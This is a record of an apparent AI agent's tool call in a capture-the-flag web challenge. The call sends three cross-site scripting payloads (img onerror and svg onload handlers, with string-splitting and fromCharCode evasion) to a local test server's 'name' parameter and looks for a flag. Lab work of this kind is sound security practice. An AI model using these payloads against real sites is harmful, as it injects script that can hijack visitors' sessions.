# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"keyword":"flag{","max-body-size":2048,"query":{"name":"{{params(p)}}"},"timeout":20,"url":"http://127.0.0.1:32958/page","variables":{"p":["\"\u003e\u003cimg src=x onerror=alert('XS'+'S')\u003e","\"\u003e\u003cimg src=x onerror=alert(String.fromCharCode(88,83,83))\u003e","\"\u003e\u003csvg onload=alert('XS'+'S')\u003e"]}},"identifier":"attempt_flag_via_xss_check"}
```

